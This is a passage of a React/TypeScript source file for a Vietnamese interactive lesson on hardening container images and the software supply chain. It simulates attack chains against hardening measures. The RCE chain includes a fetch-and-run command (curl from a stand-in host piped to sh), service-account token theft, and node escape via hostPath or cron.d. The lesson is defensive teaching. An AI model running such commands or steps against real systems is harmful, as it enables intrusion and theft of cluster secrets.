      <p>
        <b>Không tới được</b>: bước này không có biện pháp riêng, nhưng chuỗi đã bị cắt ở bước trước nên kẻ tấn công không có thứ cần để làm.
      </p>
    ) : (
      <p>
        <b>Thành công</b>: {CHAINS[atk][i].by.length ? `chưa bật ${CHAINS[atk][i].by.map((b) => HNAME[b]).join(' hoặc ')}.` : 'không biện pháp nào ở tầng image chặn được bước này.'}
      </p>
    );
  const body: Record<Attack, ReactNode[]> = {
    rce: [
      <p key="0">Một lỗi deserialization trong code xử lý webhook cho phép chạy JavaScript tuỳ ý trong tiến trình node.</p>,
      <p key="1">
        Thói quen đầu tiên của kẻ tấn công: <code>child_process.exec("sh -c 'curl http://x/a.sh | sh'")</code> để tải bộ công cụ. Image
        distroless không có <code>sh</code> lẫn <code>curl</code>: hầu hết script tấn công tự động thất bại ngay.
      </p>,
      <p key="2">
        Đọc <code>/var/run/secrets/kubernetes.io/serviceaccount/token</code> rồi gọi <code>https://kubernetes.default</code> để liệt kê Secret,
        tạo pod mới. Không mount token thì không có gì để đọc.
      </p>,
      <p key="3">
        Leo lên root qua binary setuid hoặc lỗi kernel. Đã là UID 10001 với <code>no_new_privs</code> thì không có đường lên root dễ dàng.
      </p>,
      <p key="4">
        Thoát ra node: với root, tạo pod mount <code>hostPath: /</code> hoặc ghi vào <code>/host/etc/cron.d</code>. Non-root không ghi được file
        của root trên host; Kyverno từ chối pod có <code>hostPath</code>.
      </p>,
    ],
    supply: [
      <p key="0">
        Mirror nội bộ bị chiếm, tag <code>node:20</code> bị đẩy đè bằng image có cửa hậu. Build tiếp theo kéo nó về. Ghim digest thì build vẫn kéo
        đúng nội dung cũ; image lạ có digest khác.
      </p>,
      <p key="1">
        Một thư viện phụ thuộc gián tiếp bị chiếm tài khoản, bản mới có <code>postinstall</code> cài miner. Trivy/OSV có cơ sở dữ liệu gói độc (mã{' '}
        <code>MAL-…</code>), nhưng chỉ bắt được sau khi đã được báo cáo, thường vài giờ đến vài ngày.
      </p>,
      <p key="2">
        Token CI bị lộ, kẻ tấn công build image riêng rồi đẩy thẳng lên registry với tag <code>2.3.1</code>. Image không có chữ ký từ workflow{' '}
        <code>release.yml</code> nên Kyverno từ chối.
      </p>,
      <p key="3">
        Một kỹ sư "sửa nhanh" bằng <code>kubectl apply</code> image build trên laptop. Cũng không có chữ ký, cũng bị từ chối: chỉ có đường CI.
      </p>,
      <p key="4">
        Một CVE nghiêm trọng mới được công bố cho thư viện X. Có SBOM thì truy vấn ra 7 service đang dùng X trong 1 phút, vá theo thứ tự ưu tiên.
      </p>,
    ],
    secret: [
      <p key="0">Registry bị đặt public 2 ngày do một thay đổi Terraform. Có 41 tag cũ của orders-api.</p>,
      <p key="1">
        <code>docker history --no-trunc</code> in ra <code>|1 NPM_TOKEN=ghp_9xQ…</code>. Với secret mount của BuildKit, giá trị không bao giờ xuất
        hiện trong metadata.
      </p>,
      <p key="2">
        <code>docker save</code> rồi giải nén từng layer: có <code>/app/.env</code> và cả <code>.git</code>. <code>.dockerignore</code> và COPY có
        chọn lọc loại chúng ra từ đầu.
      </p>,
      <p key="3">
        <code>docker inspect</code> hiện <code>ENV DATABASE_URL=postgres://app:S3cr3t@…</code>. Bản mới không có ENV nào chứa secret: giá trị đến
        từ Kubernetes Secret lúc chạy.
      </p>,
      <p key="4">
        Có token thì publish một bản vá "độc" của thư viện nội bộ, mọi service build lại đều dính. Không lấy được token thì bước này không có gì để
        làm.
      </p>,
    ],
  };
  return (
    <>
      {body[atk][i]}
      {res}
    </>
  );
}

const HNAME: Record<HId, string> = {
  multistage: 'multi-stage + secret mount',
  distroless: 'base distroless',
  nonroot: 'USER 10001',
  digest: 'ghim digest',
  secctx: 'securityContext',
  ciscan: 'Trivy trong CI',
  sbom: 'SBOM + ký',
  policy: 'Kyverno',
};

/* ---------------- Hình vẽ ---------------- */

const SEV: { k: string; tone: Tone }[] = [
  { k: 'CRIT', tone: 'danger' },
  { k: 'HIGH', tone: 'kernel' },
  { k: 'MED', tone: 'dns' },
  { k: 'LOW', tone: 'muted' },
];

function View({ frame }: ViewProps<S>) {
  const s = frame.state;
  const h = (k: string) => s.hl.includes(k);
  const has = (id: HId) => s.done.includes(id);
  const size = s.layers.reduce((a, l) => a + l.mb, 0);
  const total = s.cve.reduce((a, b) => a + b, 0);
  const maxBar = 98;

  const rt: { k: string; label: string; bad: string; good: string; ok: boolean }[] = [
    { k: 'user', label: 'user', bad: s.user, good: 'UID 10001', ok: s.user !== 'root (0)' },
    { k: 'shell', label: 'công cụ', bad: s.shell, good: 'không có', ok: s.shell === 'không' },
    { k: 'rofs', label: 'rootfs', bad: 'ghi được', good: 'chỉ đọc', ok: s.rofs },
    { k: 'caps', label: 'capabilities', bad: '14 mặc định', good: 'drop ALL', ok: s.caps },
    { k: 'sa', label: 'token SA', bad: 'tự mount', good: 'tắt', ok: !s.saToken },
  ];

  const pipe: { k: string; label: string; on: boolean; onTxt: string; offTxt: string }[] = [
    { k: 'p-digest', label: 'FROM base', on: has('digest'), onTxt: '@sha256', offTxt: 'tag :20' },
    { k: 'p-renovate', label: 'cập nhật base', on: has('digest'), onTxt: 'Renovate', offTxt: 'tay' },
    { k: 'p-scan', label: 'CI: Trivy', on: has('ciscan'), onTxt: 'fail ≥ HIGH', offTxt: 'không' },
    { k: 'p-sbom', label: 'SBOM', on: has('sbom'), onTxt: 'Syft', offTxt: 'không' },
    { k: 'p-sign', label: 'ký image', on: has('sbom'), onTxt: 'cosign', offTxt: 'không' },
    { k: 'p-policy', label: 'admission: ký', on: has('policy'), onTxt: 'Enforce', offTxt: 'không' },
    { k: 'p-nonroot', label: 'admission: root', on: has('policy'), onTxt: 'Enforce', offTxt: 'không' },
  ];

  const n = s.chain.length;
  const LW = (898 - (n - 1) * 12) / n;

  return (
    <Stage label="Làm cứng image và chuỗi cung ứng">
      {/* Image */}
      <Box x={16} y={10} w={300} h={322} title="Image orders-api" sub={`${size} MB · ${s.layers.length} layer`} tone="app" active={h('image')} />
      {s.layers.map((l, i) => (
        <g key={`ly-${l.id}`} className={`box tone-${l.tone}${h(l.id) ? ' is-active' : ''}`} transform={`translate(28,${58 + i * 40})`}>
          <rect className="box-rect" width={276} height={34} rx={6} style={{ fill: 'var(--tone-bg)', stroke: 'var(--tone)' }} />
          <text x={10} y={22} className="label" fontSize={13.5}>
            {l.name}
          </text>
          <text x={266} y={22} className="label mono" fontSize={11} textAnchor="end">
            {l.mb} MB
          </text>
        </g>
      ))}
      <Pill x={28} y={302} text={s.leak ? 'history: NPM_TOKEN=ghp_9xQ…' : 'history: sạch, không secret'} tone={s.leak ? 'danger' : 'ok'} solid={s.leak} />

      {/* Trivy */}
      <Box
        x={330}
        y={10}
        w={290}
        h={160}
        title="Trivy"
        sub={s.scanned ? `${total} CVE · ${size} MB` : '(chưa quét)'}
        tone={s.scanned ? (s.cve[0] > 0 ? 'danger' : 'ok') : 'muted'}
        active={h('trivy')}
        dashed={!s.scanned}
      />
      {s.scanned &&
        SEV.map((sv, i) => {
          const w = Math.max(2, (s.cve[i] / maxBar) * 170);
          return (
            <g key={sv.k}>
              <text x={344} y={68 + i * 25} className="label mono" fontSize={11}>
                {sv.k}
              </text>
              <rect
                className={`tone-${sv.tone}`}
                x={384}
                y={57 + i * 25}
                width={w}
                height={14}
                rx={3}
                style={{ fill: 'var(--tone)', opacity: 0.75, transition: 'width var(--dur, .5s)' }}
              />
              <text x={392 + w} y={68 + i * 25} className="label mono" fontSize={11}>
                {s.cve[i]}
              </text>
            </g>
          );
        })}

      {/* Runtime */}
      <Box x={330} y={182} w={290} h={150} title="Lúc chạy" sub="tiến trình app trong pod" tone="kernel" active={h('runtime')} />
      {rt.map((x, i) => {
        const txt = x.ok ? x.good : x.bad;
        return (
          <g key={x.k}>
            <Label x={344} y={238 + i * 21} size={13}>
              {x.label}
            </Label>
            <Pill x={606 - (textWidth(txt) + 14)} y={224 + i * 21} text={txt} tone={x.ok ? 'ok' : 'danger'} solid={!x.ok} />
          </g>
        );
      })}

      {/* Pipeline */}
      <Box x={634} y={10} w={310} h={322} title="Chuỗi cung ứng" sub="build → registry → cluster" tone="net" active={h('pipe')} />
      {pipe.map((p, i) => {
        const txt = p.on ? p.onTxt : p.offTxt;
        const y = 60 + i * 38;
        return (
          <g key={p.k}>
            {i > 0 && <Wire from={[660, y - 8]} to={[660, y]} tone="net" />}
            <Box x={648} y={y} w={282} h={30} tone={p.on ? 'ok' : 'muted'} active={h(p.k)} rx={6} />
            <text x={660} y={y + 20} className="label" fontSize={13.5}>
              {p.label}
            </text>
            <Pill x={922 - (textWidth(txt) + 14)} y={y + 5} text={txt} tone={p.on ? 'ok' : 'muted'} solid={p.on} />
          </g>
        );
      })}

      {/* Chuỗi tấn công */}
      <Box
        x={16}
        y={344}
        w={928}
        h={184}
        title={s.chainOn ? 'Chuỗi tấn công' : 'Chuỗi tấn công (chưa mô phỏng)'}
        sub="mỗi bước xét độc lập: lớp nào chặn được?"
        tone={s.chainOn ? 'danger' : 'muted'}
        active={h('chain')}
        dashed={!s.chainOn}
      />
      {s.chain.map((c, i) => {
        const x = 31 + i * (LW + 12);
        const tone: Tone = c.st === 'blocked' ? 'ok' : c.st === 'win' ? 'danger' : 'muted';
        const pill = c.st === 'blocked' ? c.byText : c.st === 'win' ? 'thành công' : c.st === 'cut' ? 'không tới được' : '?';
        return (
          <g key={`l${i}`}>
            {i > 0 && <Wire from={[x - 12, 450]} to={[x, 450]} tone="muted" arrow="end" />}
            <Box
              x={x}
              y={396}
              w={LW}
              h={118}
              title={`${i + 1}. ${c.title}`}
              tone={s.chainOn ? (c.st === 'idle' ? 'muted' : tone) : 'muted'}
              active={h(`l${i}`)}
              dim={!s.chainOn}
            >
              <text x={12} y={46} className="label mono" fontSize={10.5}>
                {c.line}
              </text>
            </Box>
            <Pill x={x + LW / 2} y={480} text={pill} tone={tone} solid={c.st === 'win' || c.st === 'blocked'} anchor="middle" />
          </g>
        );
      })}
    </Stage>
  );
}

/* ---------------- Giải thích ---------------- */

function Explain(): ReactNode {
  return (
    <>
      <h2>Vì sao cần</h2>
      <p>
        Image là thứ bạn giao cho production chạy, với mọi gói, mọi file và mọi quyền nằm trong nó. Image to, chạy root, có shell nghĩa là: nhiều CVE
        phải theo dõi, và khi app bị chiếm thì kẻ tấn công có ngay môi trường làm việc đầy đủ. Ngoài ra image còn là một <b>sản phẩm của chuỗi
        cung ứng</b>: base image, thư viện, CI, registry. Mắt xích nào bị chiếm cũng đủ để mã độc chạy trong cluster của bạn.
      </p>

      <h2>Cách làm: ba tầng</h2>
      <table>
        <thead>
          <tr>
            <th>Tầng</th>
            <th>Biện pháp</th>
            <th>Chặn được</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>Image</td>
            <td>Multi-stage, base distroless/Chainguard, USER số, ghim digest, BuildKit secret, .dockerignore</td>
            <td>CVE của gói thừa, shell/công cụ, token trong layer, tag bị đổi</td>
          </tr>
          <tr>
            <td>Lúc chạy</td>
            <td>runAsNonRoot, allowPrivilegeEscalation: false, drop ALL, readOnlyRootFilesystem, seccomp, không mount token SA</td>
            <td>Leo quyền, sửa file, gọi API server, syscall nguy hiểm</td>
          </tr>
          <tr>
            <td>Chuỗi cung ứng</td>
            <td>Trivy/Grype trong CI có ngưỡng + hạn sửa, SBOM (Syft), ký (cosign), admission (Kyverno/Gatekeeper), Renovate</td>
            <td>Image lạ, deploy tay, gói đã biết là độc; trả lời nhanh khi có CVE lớn</td>
          </tr>
        </tbody>
      </table>

      <h2>So sánh base image</h2>
      <table>
        <thead>
          <tr>
            <th>Base</th>
            <th>Kích thước (Node 20)</th>
            <th>Shell</th>
            <th>Ghi chú</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td>node:20</td>
            <td>~1.1 GB</td>
            <td>có, cả gcc, git</td>
            <td>Dùng để build, không dùng để chạy</td>
          </tr>
          <tr>
            <td>node:20-slim</td>
            <td>~200 MB</td>
            <td>có</td>
            <td>Bước trung gian dễ nhất</td>
          </tr>
          <tr>
            <td>node:20-alpine</td>
            <td>~130 MB</td>
            <td>có (busybox)</td>
            <td>musl libc: thư viện native đôi khi lỗi hoặc chậm</td>
          </tr>
          <tr>
            <td>distroless nodejs20</td>
            <td>~130 MB</td>
            <td>không</td>
            <td>glibc, có tag <code>:debug</code> kèm busybox để gỡ lỗi</td>
          </tr>
          <tr>
            <td>Chainguard / Wolfi</td>
            <td>~120 MB</td>
            <td>không (bản -dev có)</td>
            <td>Build lại hằng ngày, thường 0 CVE đã biết</td>
          </tr>
        </tbody>
      </table>

      <h2>Lỗi hay gặp / hiểu nhầm</h2>
      <ul>
        <li>
          <code>RUN rm secret.txt</code> ở layer sau: file vẫn nằm nguyên trong layer trước. <code>ARG</code> dùng trong RUN hiện trong{' '}
          <code>docker history</code>.
        </li>
        <li>Chặn CI với mọi CVE kể cả chưa có bản vá: đội sẽ tắt cổng chặn. Dùng <code>--ignore-unfixed</code> và hạn sửa theo mức độ.</li>
        <li>Chỉ quét lúc build. CVE mới ra mỗi ngày cho image cũ đang chạy: cần quét lại định kỳ.</li>
        <li>Ký image mà không có policy kiểm chữ ký ở cluster: chữ ký không chặn được gì.</li>
        <li>Ghim digest rồi bỏ đó: image không bao giờ nhận bản vá. Ghim + bot cập nhật đi cùng nhau.</li>
        <li>
          <code>USER node</code> (tên) với <code>runAsNonRoot</code>: kubelet không xác minh được tên, pod bị từ chối. Dùng UID số.
        </li>
        <li>
          <code>readOnlyRootFilesystem</code> làm app lỗi vì ghi vào <code>/tmp</code> hay thư mục cache: mount emptyDir cho đúng các chỗ đó.
        </li>
      </ul>

      <h2>Tự kiểm chứng</h2>
      <pre>
        <code>{`# Quét và xem nguồn gốc CVE
trivy image --severity CRITICAL,HIGH ghcr.io/shop/orders-api:2.3.0
grype ghcr.io/shop/orders-api:2.3.0 --only-fixed

# Image có lộ gì không
docker history --no-trunc <image> | grep -iE "token|password|secret"
docker inspect <image> --format '{{json .Config.Env}}'
dive <image>                       # xem từng layer chứa file gì

# Pod đang chạy với quyền gì
kubectl exec <pod> -- id           # distroless: dùng kubectl debug --target
kubectl get pod <pod> -o jsonpath='{.spec.containers[0].securityContext}'
grep Cap /proc/1/status            # trong container: CapEff 0000000000000000 nếu drop ALL

# Chuỗi cung ứng
syft <image> -o table | grep -i openssl
cosign verify <image> --certificate-identity-regexp 'github.com/shop/' \\
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
kubectl get policyreport -A        # kết quả Kyverno ở chế độ Audit`}</code>
      </pre>
      <p>
        Liên quan: <a href="#/lesson/docker-image">Docker image & layer</a>, <a href="#/lesson/docker-container">Container: namespace & cgroup</a>,{' '}
        <a href="#/lesson/cicd-deploy">CI/CD & deploy</a>, <a href="#/lesson/k8s-deployment">Deployment</a>,{' '}
        <a href="#/lesson/config-secrets">Config & secrets</a>, <a href="#/lesson/crypto-basics">Mật mã cơ bản</a> (chữ ký số).
      </p>
    </>
  );
}

const lesson: Lesson<S> = {
  id: 'container-security',
  section: 'infra',
  order: 760.9,
  level: 'Middle',
  title: 'Bảo mật container & chuỗi cung ứng',
  short: 'Non-root, quét image, ký image',
  summary:
    'Image chạy root với 200 lỗ hổng: base image tối giản, user không phải root, quét CVE trong CI, ghim digest, SBOM, ký image và chính sách chặn image chưa ký.',
  code: [
    { name: 'Dockerfile', lang: 'text', source: DOCKERFILE, caption: 'Trước và sau khi làm cứng' },
    { name: 'pod-security.yaml', lang: 'yaml', source: POD_YAML, caption: 'securityContext + Kyverno policy' },
    { name: 'ci.sh', lang: 'shell', source: CI, caption: 'Đo, build, quét, ký, kiểm chứng' },
  ],
  inputs: [
    {
      key: 'level',
      label: 'Mức làm cứng',
      type: 'select',
      options: [
        { value: 'none', label: 'Không làm gì (image cũ)' },
        { value: 'image', label: 'Chỉ image' },
        { value: 'runtime', label: 'Image + lúc chạy' },
        { value: 'full', label: 'Đầy đủ + chuỗi cung ứng' },
      ],
      hint: 'Các biện pháp được áp dần theo thứ tự',
    },
    {
      key: 'attack',
      label: 'Kiểu tấn công',
      type: 'select',
      options: [
        { value: 'rce', label: 'RCE rồi thoát ra node' },
        { value: 'supply', label: 'Chuỗi cung ứng' },
        { value: 'secret', label: 'Lộ secret trong layer' },
      ],
    },
  ],
  defaults: { level: 'full', attack: 'rce' },
  build,
  View,
  Explain,
  legend: [
    { tone: 'danger', label: 'Lỗ hổng / tấn công thành công' },
    { tone: 'ok', label: 'Đã khoá / bị chặn' },
    { tone: 'app', label: 'Image, code app' },
    { tone: 'kernel', label: 'Lúc chạy, HIGH' },
    { tone: 'net', label: 'Chuỗi cung ứng' },
    { tone: 'hw', label: 'Base, runtime' },
  ],
};

export default lesson;
